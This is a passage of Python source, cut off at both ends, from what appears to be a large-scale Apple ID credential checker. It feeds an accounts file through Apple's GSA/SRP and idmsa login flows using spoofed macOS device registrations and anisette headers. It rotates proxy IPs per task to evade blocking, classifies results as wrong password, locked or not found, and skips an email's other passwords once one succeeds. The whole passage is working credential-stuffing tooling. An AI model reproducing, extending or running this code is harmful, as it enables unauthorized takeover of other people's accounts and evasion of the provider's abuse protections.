    from fastcheck.status import account_information_incorrect
    if account_information_incorrect(result):
        result['retry_exhausted'] = 'account_information_incorrect'
        result['status'] = 'not_found'
    return result


def local_exception_used_proxy(gsa_started, anisette_proxy):
    """Whether a caught local network error proves the current proxy failed.

    Direct Anisette/OTP requests do not traverse the task proxy. Their DNS or
    provider failures must not drain the IP pool.
    """
    return bool(gsa_started or anisette_proxy)


def local_exception_result(exc):
    """Turn a caught local exception into a safe, classifiable result.

    Network exception messages can contain proxy credentials or request data, so
    only exception class names are persisted.  Transport failures are explicit
    timeouts and therefore enter the normal retry path; programming errors stay
    undetermined but retain a useful class name instead of becoming a blank row.
    """
    pending, seen, names = [exc], set(), []
    while pending and len(seen) < 12:
        value = pending.pop()
        if not isinstance(value, BaseException) or id(value) in seen:
            continue
        seen.add(id(value))
        names.append(type(value).__name__)
        pending.extend((value.__cause__, value.__context__))
        pending.extend(arg for arg in value.args if isinstance(arg, BaseException))
        reason = getattr(value, 'reason', None)
        if isinstance(reason, BaseException):
            pending.append(reason)
    names = names or ['Exception']
    joined = ' '.join(names).casefold()
    transient = any(token in joined for token in (
        'timeout', 'connection', 'proxy', 'socket', 'ssl', 'tls', 'urlerror',
        'remote', 'eof', 'brokenpipe', 'network', 'websocket', 'http',
    ))
    result = {
        'status': 'timeout' if transient else 'error',
        'kind': names[0],
        'stage': 'local',
        'detail': ('本地链路异常: ' if transient else '本地程序异常: ')
                  + ' <- '.join(names[:4]),
    }
    if transient:
        result['http'] = 0
    return result


def classify_web(web, trace=None):
    """web(idmsa) 的 detail 是中文，不能走英文关键词匹配，直接看 ec。"""
    trace = trace if isinstance(trace, dict) else {}
    complete = trace.get('complete') if isinstance(trace.get('complete'), dict) else {}
    latest = complete or (trace.get('init') if isinstance(trace.get('init'), dict) else {})
    try:
        ec = int(web.get('apple_ec'))
    except (TypeError, ValueError):
        ec = None
    try:
        http = int(latest.get('http') or web.get('http') or 0)
    except (TypeError, ValueError):
        http = 0
    if ec == -20209:
        return 'security_lock'      # 账户已锁定（与 GSA 的 locked 对应）
    if ec == -20101:
        return 'wrong_password'     # 账户信息不正确
    if ec in (-20970,):
        return 'not_found'
    if ec == -22421 or http in (500, 502, 503, 504):
        return 'web_unavailable'    # 链路/前置层拒绝，不代表账号状态
    if http == 0:
        return 'web_timeout'
    return str(web.get('status') or 'error')


def web_retryable(status):
    """Web 链路故障或无法细分的 error 都换出口重试。"""
    return status in ('web_timeout', 'web_unavailable', 'error')


def retry_attempt_state(context):
    """Return phase and independent GSA/Web attempt counters for one dequeue."""
    context = context if isinstance(context, dict) else {}
    phase = str(context.get('retry_phase') or 'gsa')
    gsa_attempts = (int(context.get('attempts') or 0)
                    + (0 if phase == 'web' else 1))
    web_attempts = int(context.get('web_attempts') or 0)
    return phase, gsa_attempts, web_attempts


def should_defer_web_retry(status, attempts, retries, stopped=False):
    """Give Web its own initial request plus ``retries`` queued retries."""
    return (web_retryable(status) and int(attempts) <= max(0, int(retries))
            and not bool(stopped))


def merge_result_events(results, events):
    """Merge one process-local batch of completed worker events.

    Workers build rows independently and never acquire the global statistics
    lock.  The process-local merger calls this function once per batch while
    holding that lock, so live snapshots remain coherent without making every
    worker serialize behind a per-result critical section.
    """
    for event in events:
        row = event['row']
        final_status = event['final_status']
        raw_status = event['raw_status']
        results['done'] += 1
        results['cpu'] += event['thread_cpu'] / 1000.0
        results['by_status'][final_status] = (
            results['by_status'].get(final_status, 0) + 1)
        results.setdefault('by_raw', {})
        results['by_raw'][raw_status] = results['by_raw'].get(raw_status, 0) + 1
        seg = results.setdefault('seg', {
            name: collections.deque(maxlen=SEGMENT_SAMPLE_CAP)
            for name in ('ip', 'otp', 'chk', 'gap', 'loop',
                         'chk_cpu', 'bucket_cpu', 'otp_cpu', 'tail_cpu')
        })
        seg['chk_cpu'].append(event['chk_cpu'])
        seg['bucket_cpu'].append(event['bucket_cpu'])
        seg['otp_cpu'].append(event['otp_cpu'])
        seg['tail_cpu'].append(event['tail_cpu'])
        seg['gap'].append(event['gap_ms'])
        seg['loop'].append(event['loop_ms'])
        seg['ip'].append(event['ip_ms'])
        seg['otp'].append(event['otp_ms'])
        seg['chk'].append(event['chk_ms'])
        if event['otp_metric'] == 'hit':
            results['otp_hit'] = results.get('otp_hit', 0) + 1
        elif event['otp_metric'] == 'fetch':
            results['otp_fetch'] = results.get('otp_fetch', 0) + 1
        if event['attempts'] > 1 or event['web_attempts'] > 1:
            results['retried'] = results.get('retried', 0) + 1
            by_retry = results.setdefault('by_retry', {})
            reason = event['retry_reason'] or '?'
            by_retry[reason] = by_retry.get(reason, 0) + 1
        if event['web_method']:
            by_method = results.setdefault('by_method', {})
            method = event['web_method']
            by_method[method] = by_method.get(method, 0) + 1
        if event['web_status']:
            by_web = results.setdefault('by_web', {})
            web_status = event['web_status']
            by_web[web_status] = by_web.get(web_status, 0) + 1
            http_tag = str(event['web_http'] or '')
            cross_key = (f"{event['gsa_status']} → {web_status}"
                         + (f' (HTTP {http_tag})' if http_tag else ''))
            cross = results.setdefault('cross', {})
            cross[cross_key] = cross.get(cross_key, 0) + 1
        if results['done'] % 10 == 0:
            results['samples'].append(row)
        latency_bucket = max(0, int(round(event['elapsed'])))
        latency_hist = results['latency_hist']
        latency_hist[latency_bucket] = latency_hist.get(latency_bucket, 0) + 1
        results['recent'].append(row)


def fetch_usable_ip(api, timeout=8.0, attempts=4):
    for _ in range(attempts):
        proxy = fetch_one_ip(api)
        if proxy and proxy_alive(proxy, timeout):
            return proxy
    return None


def fetch_one_ip(api):
    """领一条 IP。失败返回 None，由调用方重试。"""
    try:
        with urllib.request.urlopen(api.format(num=1), timeout=20) as resp:
            body = resp.read().decode('utf-8', 'replace')
    except Exception:
        return None
    for line in body.splitlines():
        line = line.strip()
        if line and ':' in line and not line.startswith('{'):
            # 供应商返回的是 SOCKS5 端口：必须显式声明协议，
            # 否则 requests 会补成 http:// 去发 CONNECT，服务器直接断开。
            return line if '://' in line else f'socks5h://{line}'
    return None


def proxy_api_default():
    """凭据不进源码：优先环境变量，其次 secrets.json，最后 conf.json。"""
    env = os.environ.get('GSA_PROXY_API')
    if env:
        return env
    for name in ('secrets.json', 'conf.json'):
        path = os.path.join(os.path.dirname(os.path.abspath(__file__)), name)
        try:
            with open(path, encoding='utf-8') as handle:
                value = json.load(handle).get('proxy_api')
            if isinstance(value, str) and '{num}' in value:
                return value
        except (OSError, ValueError):
            continue
    return ''


def final_progress_fields(results):
    """Copy authoritative terminal counters out of mutable worker state."""
    return {'by_status': dict(results.get('by_status') or {}),
            'recent': list(results.get('recent') or [])}


def write_startup_live(path, startup, **fields):
    """Atomically publish startup progress before the regular live writer exists."""
    payload = {
        'started': time.strftime('%H:%M:%S'), 'elapsed': 0,
        'total': 0, 'done': 0, 'rate': 0, 'per_hour': 0, 'eta': None,
        'threads': 0, 'processes': 1, 'backend': None, 'engine': 'threading',
        'cpu_seconds': 0, 'cpu_cores': 0, 'cpu_per_account': 0,
        'by_status': {}, 'recent': [], 'finished': False,
        'startup': dict(startup or {}),
    }
    payload.update(fields)
    atomic_json_replace(os.path.abspath(path), payload)


class ProcessDeviceHeaderCache:
    """Short-lived public headers bound to one process-owned device slot."""

    def __init__(self, clock=time.monotonic):
        self.clock = clock
        self.lock = threading.Lock()
        self.entries = {}

    def take(self, slot, reuse):
        if int(reuse) <= 0:
            return None
        with self.lock:
            entry = self.entries.get(int(slot))
            if (not entry or entry['expires'] <= self.clock()
                    or entry['used'] >= int(reuse)):
                self.entries.pop(int(slot), None)
                return None
            entry['used'] += 1
            return dict(entry['headers'])

    def bind_used(self, slot, headers, ttl, reuse):
        if int(reuse) <= 0:
            return
        with self.lock:
            self.entries[int(slot)] = {
                'headers': dict(headers), 'used': 1,
                'expires': self.clock() + max(1.0, float(ttl)),
            }

    def invalidate(self, slot):
        with self.lock:
            self.entries.pop(int(slot), None)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--accounts', default='/Users/xxx/Downloads/测试.txt')
    ap.add_argument('--source-index', default='', dest='source_index',
                    help='已发布的稀疏索引；按范围读取时不再全量加载文件')
    ap.add_argument('--byte-plan', default='', dest='byte_plan',
                    help='固定字节分片计划；启用后不上传、不计数、不建立账号索引')
    ap.add_argument('--byte-shard', type=int, default=-1, dest='byte_shard')
    ap.add_argument('--byte-task-id', default='', dest='byte_task_id')
    ap.add_argument('--pause-file', default='', dest='pause_file',
                    help='存在时停止领取新账号，已领取线程完成后安全退出')
    ap.add_argument('--max-line-bytes', type=int, default=64 * 1024,
                    dest='max_line_bytes')
    ap.add_argument('--api', default=proxy_api_default())
    ap.add_argument('--fastcheck', default='',
                    help='fastcheck 所在目录；留空则用包内自带的 fastcheck/')
    ap.add_argument('--device-root', default='./data/devices-macos14-4-1-macosx')
    ap.add_argument('--device-slots', default=None,
                    help='本进程独占槽位，逗号分隔；未传=加载全部，- = 空分组')
    ap.add_argument('--new-slot-start', type=int, default=0, dest='new_slot_start',
                    help='本进程注册新设备时的首个槽位')
    ap.add_argument('--new-slot-step', type=int, default=1, dest='new_slot_step',
                    help='本进程新增槽位步长（多进程时避免重叠）')
    ap.add_argument('--threads', type=int, default=50)
    ap.add_argument('--limit', type=int, default=0, help='0=全部')
    ap.add_argument('--offset', type=int, default=0, help='从第几条账号开始（多进程切分用）')
    ap.add_argument('--slot-base', type=int, default=0, dest='slot_base',
                    help='设备槽位基址，多进程时各进程不重叠')
    ap.add_argument('--timeout', type=float, default=20.0,
                    help='统一流程超时：注册设备、公共头、每次账号验证和 Web 复核各自独立')
    ap.add_argument('--retries', type=int, default=0,
                    help='协议内重试（同一 IP 同一公共头），一般留 0')
    ap.add_argument('--no-fix-os', action='store_true', dest='no_fix_os',
                    help='不覆盖 macOS 10.12 的设备头（默认会覆盖成 14.0，避免 -23782）')
    ap.add_argument('--item-timeout', type=float, default=None, dest='item_timeout',
                    help=argparse.SUPPRESS)  # 旧命令兼容；不再限制整条账号总耗时
    ap.add_argument('--retry', type=int, default=2, dest='retry',
                    help='外层重试：http=0 / 5xx / -22421 时换 IP 重来（0=不重试）')
    ap.add_argument('--no-register', action='store_true')
    ap.add_argument('--register-workers', type=int, default=0,
                    help='并发注册设备数上限，0=每个工作线程可独立注册')
    ap.add_argument('--anisette-workers', type=int, default=0,
                    help='并发请求公共头的上限，0=跟随本进程线程数（不额外限制）')
    ap.add_argument('--verify-web', action='store_true', dest='verify_web',
                    help='GSA 返回 au=repair 时，用 web 协议(idmsa)细分一次')
    ap.add_argument('--web-timeout', type=float, default=20.0, dest='web_timeout')
    ap.add_argument('--no-client-cache', action='store_true',
                    help='关闭 Client 复用（每条都新建，用于对照）')
    ap.add_argument('--anisette-proxy', action='store_true',
                    help='公共头也走代理（机房 IP 直连 sidestore 被墙时必须开）')
    ap.add_argument('--anisette-timeout', type=float, default=20.0,
                    dest='anisette_timeout',
                    help='anisette 单次请求超时；连不上时会快速失败')
    ap.add_argument('--register-timeout', type=float, default=20.0,
                    dest='register_timeout',
                    help='设备初始化总超时；预算内退避重试，耗尽后账号记为超时')
    ap.add_argument('--device-max-uses', type=int, default=100,
                    dest='device_max_uses',
                    help='每台设备最多完成多少条账号；达到后销毁并注册新设备，0=不限')
    ap.add_argument('--per-ip', type=int, default=1,
                    help='一条 IP 跑多少条账号（1=每个任务换新 IP，走 IP 池 rotate）')
    ap.add_argument("--otp-reuse", type=int, default=15, dest="otp_reuse",
                    help='一个公共头能验多少条账号（实测 15-20 安全，0=每条都换）')
    ap.add_argument('--ip-ttl', type=float, default=50.0, help='单条 IP 可用秒数（供应商 60 秒）')
    ap.add_argument('--ip-batch', type=int, default=1000, help='单次最多拉多少条')
    ap.add_argument('--ip-interval', type=float, default=1.0, help='supplier 补货检查间隔秒（1 秒一次补）')
    ap.add_argument('--no-ip-pool', action='store_true', help='关掉池，回到每线程自取')
    ap.add_argument('--no-precheck', action='store_true')
    ap.add_argument('--precheck-timeout', type=float, default=8.0)
    ap.add_argument('--out', default='./data/simple-run.jsonl')
    ap.add_argument('--live', default='./data/live.json', help='实时状态文件，供页面读取')
    ap.add_argument('--success-registry', default='', dest='success_registry',
                    help='跨进程成功邮箱登记库；成功后同邮箱后续密码不再请求')
    ap.add_argument('--cleanup-success', action='store_true', dest='cleanup_success',
                    help='单进程结束后原子删除成功邮箱的其他文本行')
    args = ap.parse_args()
    if args.offset < 0 or args.limit < 0 or args.threads < 1:
        ap.error('offset/limit must be >= 0 and threads must be >= 1')
    flow_timeout = max(1.0, float(args.timeout or 20.0))
    args.timeout = flow_timeout
    args.anisette_timeout = flow_timeout
    args.register_timeout = flow_timeout
    args.web_timeout = flow_timeout
    startup_started = time.monotonic()
    success_registry = None
    startup_state = {
        'phase': 'device_scan', 'message': '正在扫描持久化设备',
        'process_ready': 1, 'process_total': 1,
        'device_discovered': 0, 'device_loaded': 0,
        'device_ready': 0, 'device_target': max(0, int(args.threads)),
        'device_registering': 0,
        'proxy_target': 0, 'proxy_fetched': 0, 'proxy_available': 0,
        'proxy_api_calls': 0, 'proxy_round': 0,
        'public_header_retries': 0,
    }

    def publish_startup(phase=None, message=None, **updates):
        if phase is not None:
            startup_state['phase'] = phase
        if message is not None:
            startup_state['message'] = message
        startup_state.update(updates)
        startup_state['elapsed'] = round(time.monotonic() - startup_started, 1)
        write_startup_live(
            args.live, startup_state, threads=args.threads,
            accounts=args.accounts, elapsed=startup_state['elapsed'])

    publish_startup()
    if args.success_registry:
        publish_startup('result_store', '正在连接共享结果库')
        success_registry = SuccessfulAccountRegistry(args.success_registry)
    nofile_limit = ensure_open_file_limit(args.threads)

    _here = os.path.dirname(os.path.abspath(__file__))
    _local = os.path.join(_here, 'fastcheck')
    if os.path.isdir(_local):
        sys.path.insert(0, _here)            # 让 import fastcheck 命中包内的
    elif args.fastcheck and os.path.isdir(args.fastcheck):
        sys.path.insert(0, args.fastcheck)
    else:
        raise SystemExit(
            f'找不到 fastcheck 模块。应放在 {_local}，'
            f'或用 --fastcheck 指定目录')
    from fastcheck.protocols import gsa_status as gs
    from fastcheck.devices import (DevicePool, count_registered_devices,
                                   registered_device_slots)
    from fastcheck.protocols.srp_auth import SRP_MATH_BACKEND
    from fastcheck.status import result_bucket

    assigned_slots = []
    if args.device_slots is None:
        assigned_slots = registered_device_slots(
            args.device_root, 'https://new.ani.sidestore.io')
    elif args.device_slots.strip() not in ('', '-'):
        assigned_slots = [int(value) for value in args.device_slots.split(',')
                          if value.strip() and int(value) > 0]
    publish_startup(
        'device_load', '正在读取已注册设备',
        device_discovered=len(assigned_slots))
    new_slot_start = int(args.new_slot_start or 0)
    if new_slot_start <= 0:
        new_slot_start = max(assigned_slots or [args.slot_base]) + 1
    # Each process owns its assigned slots and loads them into memory once.
    # New slot sequences are disjoint when run_mp supplies a step > 1.
    device_pool = DevicePool(
        args.device_root, 'https://new.ani.sidestore.io',
        max_devices=max(args.slot_base + args.threads, new_slot_start,
                        *(assigned_slots or [1])), in_memory=True,
        worker_use_limit=args.device_max_uses)
    loaded_devices = device_pool.configure_worker_slots(
        assigned_slots, new_slot_start=new_slot_start,
        new_slot_step=args.new_slot_step)
    publish_startup(device_loaded=loaded_devices, device_ready=loaded_devices)

    os.makedirs(os.path.dirname(args.out) or '.', exist_ok=True)
    byte_mode = bool(args.byte_plan)
    byte_state = None
    if byte_mode:
        if args.byte_shard < 0:
            ap.error('--byte-shard is required with --byte-plan')
        rows, ledger, checkpoint, byte_state, planned_threads = \
            open_byte_account_rows(
                args.accounts, args.byte_plan, args.byte_shard, args.out,
                task_id=args.byte_task_id, limit=args.limit,
                max_line_bytes=args.max_line_bytes)
        if int(planned_threads) != int(args.threads):
            raise SystemExit('worker thread count differs from immutable byte plan')
        source_reader = None
        source_mode = 'byte_shard'
        row_count = 0
        resumed_done = int(checkpoint['durable_valid_terminal'])
        resumed_status = dict(checkpoint.get('status_counts') or {})
        remaining_count = max(1, int(args.threads))
    else:
        rows, row_count, source_reader, source_mode = open_account_rows(
            args.accounts, args.source_index, args.offset, args.limit)
        from gsanode import LocalResultLedger
        if source_reader is not None:
            source_identity = str(source_reader.metadata.get('source_sha256') or '')
        else:
            stat = os.stat(args.accounts)
            source_identity = f'{os.path.realpath(args.accounts)}:{stat.st_size}:{stat.st_mtime_ns}'
        ledger = LocalResultLedger(
            args.out + '.ledger.sqlite3', source_identity=source_identity,
            row_start=max(0, int(args.offset)), row_count=row_count)
        checkpoint = ledger.checkpoint()
        resumed_done = int(checkpoint['committed'])
        resumed_status = ledger.status_counts()
        if resumed_done:
            ledger.rebuild_jsonl(args.out)
            rows = ledger.filter_uncommitted(rows)
        remaining_count = max(0, row_count - resumed_done)
    startup_device_target = min(remaining_count, max(1, args.threads))
    publish_startup(
        'proxy_fetch', '正在预热代理 IP', total=row_count,
        device_target=startup_device_target)
    source_label = ('字节分片（总数边读边发现）' if byte_mode
                    else f'账号 {row_count} 条（offset={args.offset}）')
    print(f'{source_label} | 线程 {args.threads} '
          f'| 本进程设备 {loaded_devices} 台 | 新槽位 {new_slot_start} '
          f'步长 {max(1, args.new_slot_step)} | SRP {SRP_MATH_BACKEND}')
    if nofile_limit is not None:
        print(f'文件描述符上限 {nofile_limit}')
    if SRP_MATH_BACKEND != 'gmpy2':
        print('  警告：gmpy2 未生效，SRP 单次约 9.8ms 而不是 2.2ms')

    _aw = int(args.anisette_workers)
    anisette_limit = anisette_concurrency_limit(
        args.threads, _aw, proxied=args.anisette_proxy)
    anisette_gate = threading.Semaphore(anisette_limit)
    print(f'公共头并发上限 {anisette_limit}'
          f'{"（自动）" if _aw <= 0 else ""}')
    ip_pool = None
    if not args.no_ip_pool:
        from gsafast.ippool import IpPool
        ip_pool = IpPool(args.api, threads=args.threads, ttl=args.ip_ttl,
                         per_ip=args.per_ip, batch=args.ip_batch,
                         refill_interval=args.ip_interval,
                         rotate=(args.per_ip <= 1))
        proxy_target = min(ip_pool.initial_max, int(ip_pool.threads * 2))
        publish_startup(proxy_target=proxy_target)

        def proxy_warm_progress(progress):
            fetched = int(progress.get('fetched') or 0)
            publish_startup(
                'proxy_fetch',
                f'正在拉取代理 IP（{fetched}/{int(progress.get("target") or proxy_target)}）',
                proxy_target=int(progress.get('target') or proxy_target),
                proxy_fetched=fetched, proxy_available=fetched,
                proxy_api_calls=int(progress.get('api_calls') or 0),
                proxy_round=int(progress.get('round') or 0),
                proxy_last_fetch_ms=progress.get('last_fetch_ms'))

        warmed = ip_pool.warm(extra=1, progress=proxy_warm_progress)
        ip_pool.start()
        publish_startup(
            'device_register', '代理池就绪，正在准备设备',
            proxy_fetched=warmed, proxy_available=warmed)
        print(f'IP 池: 预热 {warmed} 条（每线程先分 1 条，其余共享） '
              f'ttl={args.ip_ttl:.0f}s 单次上限={args.ip_batch}')
    else:
        publish_startup(
            'device_register', '未启用代理池，正在准备设备',
            proxy_target=0, proxy_fetched=0, proxy_available=0)

    # 设备与公共头准备好之前不分配账号。共享队列仅在真正准备发业务
    # 请求时弹出一条，因此注册等待/失败不会污染任何账号结果。
    task_queue = DelayedRetryQueue(
        iter(rows), ready_max=STREAM_READ_AHEAD_RECORDS,
        max_records=STREAM_MAX_QUEUED_RECORDS,
        max_bytes=STREAM_MAX_QUEUED_BYTES)
    active_workers = min(remaining_count, max(1, args.threads))
    missing_devices = max(0, active_workers - loaded_devices)
    print(f'账号进入共享待领队列 {remaining_count} 条；'
          f'已恢复 {resumed_done} 条；启动 {active_workers} 个工作线程；'
          f'缺设备线程自行注册 {0 if args.no_register else missing_devices} 台')

    def pending_task_count():
        return task_queue.pending()

    def take_task():
        return task_queue.take()
    lock = _new_state_lock()
    sink_lock = threading.Lock()       # 结果落盘不占用状态锁
    info_gate = threading.Lock()       # 全进程只获取一次 anisette 客户端信息
    info_cache = {}
    # ByteResultLedger owns and reconciles its JSONL projection.  Opening the
    # same path here would create a second writer and break crash recovery.
    sink = (None if byte_mode else
            open(args.out, 'a' if resumed_done else 'w', encoding='utf-8'))
    result_queue_max = max(256, min(4096, active_workers * 2))
    result_events = queue.Queue(maxsize=result_queue_max)
    result_stop = object()
    result_failure = []
    stats_runtime = {'batches': 0, 'events': 0, 'max_batch': 0, 'cpu': 0.0}
    worker_leases = {}         # tid -> process-local in-memory device claim
    device_headers = ProcessDeviceHeaderCache()
    started = time.perf_counter()
    wall_started = time.time()
    proc_cpu_start = time.process_time()
    main_cpu0 = time.thread_time()      # 主线程 CPU（写盘、序列化都在这里）
    results = {'done': resumed_done, 'cpu': 0.0,
               'by_status': resumed_status, 'per_thread_cpu': [],
               'per_thread_count': [], 'samples': [], 'ip_fail': 0,
               'latency_hist': {},
               'total': row_count, 'expected': row_count, 'started': started,
               'recent': collections.deque(maxlen=12),
               'device_ready': set(), 'device_in_use': set(),
               'device_registering': set(), 'register_errors': 0,
               'register_error_types': {}, 'device_retired': 0,
               'threads_created': 0, 'workers_started': 0,
               'accounts_claimed': 0, 'public_header_waiting': 0,
               'public_header_ready': 0, 'public_header_retries': 0}
    results['checkpoint'] = checkpoint
    stop = threading.Event()
    pause_requested = threading.Event()
    first_result = threading.Event()
    first_public_header = threading.Event()
    device_pool_cv = threading.Condition()
    device_inventory = {'ready': loaded_devices, 'registering': 0}
    startup_runtime_lock = threading.Lock()
    startup_runtime = {
        'threads_created': 0, 'workers_started': 0,
        'accounts_claimed': 0, 'public_header_waiting': 0,
        'public_header_ready': 0, 'public_header_retries': 0,
    }

    def watch_pause_request():
        while not stop.is_set() and not pause_requested.is_set():
            if args.pause_file and os.path.isfile(args.pause_file):
                pause_requested.set()
                task_queue.request_pause()
                with device_pool_cv:
                    device_pool_cv.notify_all()
                return
            stop.wait(0.1)

    pause_thread = threading.Thread(
        target=watch_pause_request, name='pause-watch', daemon=True)
    pause_thread.start()

    # 每个工作线程只写自己的两个定长槽位；live_writer 只读快照，避免为了
    # 埋点再引入一个全局锁。current 能回答“现在卡在哪”，wall_seconds 能
    # 回答“累计时间耗在哪”。这两个口径会同时写入 live.json 和
    # live-*-stages.jsonl，便于服务器运行时直接对比。
    worker_stage_names = (
        'startup_gate', 'device', 'device_info', 'proxy_acquire',
        'header_cache', 'header_fetch', 'account_queue', 'apple_check',
        'retry_ip', 'retry_backoff', 'result_write', 'idle', 'done',
    )
    worker_stage_index = {name: index for index, name in enumerate(worker_stage_names)}
    worker_stage = [worker_stage_index['startup_gate']] * active_workers
    worker_stage_since = [time.perf_counter()] * active_workers
    worker_stage_totals = [[0.0] * len(worker_stage_names)
                           for _ in range(active_workers)]

    def mark_worker_stage(tid, name):
        if not (0 <= int(tid) < active_workers):
            return
        now = time.perf_counter()
        previous = worker_stage[tid]
        worker_stage_totals[tid][previous] += max(
            0.0, now - worker_stage_since[tid])
        worker_stage[tid] = worker_stage_index[name]
        worker_stage_since[tid] = now

    def worker_stage_snapshot():
        now = time.perf_counter()
        current = {name: 0 for name in worker_stage_names}
        wall = [0.0] * len(worker_stage_names)
        current_ages = [[] for _ in worker_stage_names]
        for tid, stage_index in enumerate(worker_stage):
            age = max(0.0, now - worker_stage_since[tid])
            current[worker_stage_names[stage_index]] += 1
            current_ages[stage_index].append(age)
            totals = worker_stage_totals[tid]
            for index, value in enumerate(totals):
                wall[index] += value
            wall[stage_index] += age
        oldest_ms, p50_ms = {}, {}
        for index, ages in enumerate(current_ages):
            if ages:
                ordered = sorted(ages)
                name = worker_stage_names[index]
                oldest_ms[name] = round(ordered[-1] * 1000, 1)
                p50_ms[name] = round(ordered[len(ordered) // 2] * 1000, 1)
        return {
            'current': current,
            'wall_seconds': {name: round(wall[index], 3)
                             for index, name in enumerate(worker_stage_names)},
            'current_p50_ms': p50_ms,
            'current_oldest_ms': oldest_ms,
        }

    SAMPLE_CAP = 4000          # 历史样本上限，超出只保留最近的一批

    def result_merger():
        """Batch process-local worker results and write JSONL outside the lock."""
        cpu0 = time.thread_time()
        closing = False
        try:
            while not closing:
                item = result_events.get()
                if item is result_stop:
                    break
                batch = [item]
                # A 2ms window is short enough for live progress and long enough
                # for a large completion wave to share one statistics lock entry.
                deadline = time.monotonic() + 0.002
                while len(batch) < 256:
                    remaining = deadline - time.monotonic()
                    if remaining <= 0:
                        break
                    try:
                        item = result_events.get(timeout=remaining)
                    except queue.Empty:
                        break
                    if item is result_stop:
                        closing = True
                        break
                    batch.append(item)
                # SQLite is the resumable fact source. JSONL is a compatible
                # projection and can be rebuilt from the ledger after a torn
                # write. Admission is released only after both are durable.
                persisted_batch = batch
                ledger_state = ledger.commit_batch(
                    event['ledger_row'] for event in persisted_batch)
                if sink is not None:
                    with sink_lock:
                        sink.write('\n'.join(event['line'] for event in persisted_batch) + '\n')
                        sink.flush()
                with lock:
                    batch = [event for event in persisted_batch
                             if not event.get('_control')]
                    merge_result_events(results, batch)
                    results['checkpoint'] = ledger_state
                    if len(results['samples']) > SAMPLE_CAP:
                        del results['samples'][:-SAMPLE_CAP]
                task_queue.complete_tickets(
                    event['_scheduler_ticket'] for event in persisted_batch)
                stats_runtime['batches'] += 1
                stats_runtime['events'] += len(persisted_batch)
                stats_runtime['max_batch'] = max(
                    stats_runtime['max_batch'], len(persisted_batch))
                stats_runtime['cpu'] = round(time.thread_time() - cpu0, 3)
                first_result.set()
        except BaseException as exc:                              # noqa: BLE001
            result_failure.append(exc)
            stop.set()
            task_queue.stop()
        finally:
            stats_runtime['cpu'] = round(time.thread_time() - cpu0, 3)

    def publish_result_event(event):
        event = compact_result_event(event)
        event['_scheduler_ticket'] = task_queue.terminal_ticket()
        while True:
            if result_failure:
                raise RuntimeError(
                    f'result merger failed: {type(result_failure[0]).__name__}')
            try:
                result_events.put(event, timeout=0.1)
                return
            except queue.Full:
                if stop.is_set() and result_failure:
                    raise RuntimeError('result merger stopped while queue was full')

    def live_writer():
        """每秒把当前进度写成 JSON。分位数只在 done 变化时重算。"""
        wcpu0 = time.thread_time()
        path = args.live
        stage_log_path = os.path.splitext(path)[0] + '-stages.jsonl'
        stage_log_last = 0.0
        os.makedirs(os.path.dirname(path) or '.', exist_ok=True)
        cached = {'done': -1, 'p50': None, 'p90': None}
        while not stop.is_set():
            with lock:
                done = results['done']
                elapsed = time.perf_counter() - started
                by_status = dict(results['by_status'])
                cpu = results['cpu']
                recent = list(results['recent'])
                device_in_use = len(results['device_in_use'])
                device_registering = len(results['device_registering'])
                workers_started = results.get('workers_started', 0)
                threads_created = results.get('threads_created', 0)
                accounts_claimed = results.get('accounts_claimed', 0)
                public_header_waiting = results.get('public_header_waiting', 0)
                public_header_ready = results.get('public_header_ready', 0)
                public_header_retries = results.get('public_header_retries', 0)
                register_errors = results['register_errors']
                register_error_types = dict(results['register_error_types'])
                latency_hist = dict(results['latency_hist'])
                samples = results['samples']
                if len(samples) > SAMPLE_CAP:
                    del samples[:-SAMPLE_CAP]
                if done != cached['done']:                      # 只有新增结果才重算
                    count = sum(latency_hist.values())
                    median = histogram_median(latency_hist)
                    cached['p50'] = round(median) if median is not None else None
                    cached['p90'] = histogram_value_at(
                        latency_hist, int(count * .9)) if count else None
                    cached['done'] = done
            with device_pool_cv:
                inventory_ready = int(device_inventory['ready'])
                inventory_registering = int(device_inventory['registering'])
            # 高频实时帧只能使用本进程内存计数。旧实现让四个子进程每秒
            # 各自遍历整个持久设备池并读取数千个 JSON，结果业务继续写入
            # 而 live writer 卡在磁盘扫描，页面长期显示 0。
            device_registered = inventory_ready
            pool_snapshot = ip_pool.snapshot() if ip_pool is not None else None
            worker_stages = worker_stage_snapshot()
            startup_snapshot = dict(startup_state)
            startup_snapshot.update({
                'elapsed': round(elapsed, 1),
                'device_loaded': loaded_devices,
                'device_ready': inventory_ready,
                'device_target': active_workers,
                'device_registering': inventory_registering,
                'device_in_use': device_in_use,
                'workers_started': workers_started,
                'threads_created': threads_created,
                'accounts_claimed': accounts_claimed,
                'business_inflight': max(0, accounts_claimed - done),
                'public_header_waiting': public_header_waiting,
                'public_header_ready': public_header_ready,
                'public_header_retries': public_header_retries,
                'public_header_limit': anisette_limit,
            })
            if pool_snapshot is not None:
                startup_snapshot.update({
                    'proxy_fetched': int(pool_snapshot.get('fetched') or 0),
                    'proxy_available': int(pool_snapshot.get('available') or 0),
                    'proxy_api_calls': int(pool_snapshot.get('api_calls') or 0),
                })
            if done:
                startup_snapshot.update(
                    phase='running', message='业务校验已开始')
            elif workers_started:
                startup_snapshot.update(
                    phase='public_header',
                    message=(f'正在获取公共头（就绪 {public_header_ready}/'
                             f'{workers_started}，并发上限 {anisette_limit}）'))
            elif active_workers and inventory_ready < active_workers:
                startup_snapshot.update(
                    phase='device_register',
                    message=f'正在准备设备（{inventory_ready}/{active_workers}）')
            else:
                startup_snapshot.update(
                    phase='ready', message='代理和设备已就绪，正在启动工作线程')
            ms = None
            dynamic_total = results['total']
            if byte_mode:
                dynamic_total = max(
                    done, int(byte_state.get('discovered_valid') or 0))
                results['total'] = dynamic_total
            payload = {
                'started': time.strftime('%H:%M:%S', time.localtime(wall_started)),
                'elapsed': round(elapsed, 1),
                'total': results['total'], 'done': done,
                'rate': round(done / elapsed, 2) if elapsed else 0,
                'per_hour': round(done / elapsed * 3600) if elapsed else 0,
                'eta': round((results['total'] - done) / (done / elapsed), 0)
                       if done and elapsed else None,
                'threads': args.threads, 'processes': 1, 'backend': SRP_MATH_BACKEND,
                'engine': 'threading',
                'accounts': args.accounts,
                'cpu_seconds': round(cpu, 2),
                'cpu_cores': round(cpu / elapsed, 3) if elapsed else 0,
                'cpu_per_account': round(cpu / done * 1000, 1) if done else 0,
                # 进程口径：包含所有线程（业务 + supplier + 主线程），单进程时可信
                'proc_cpu_seconds': round(time.process_time() - proc_cpu_start, 2),
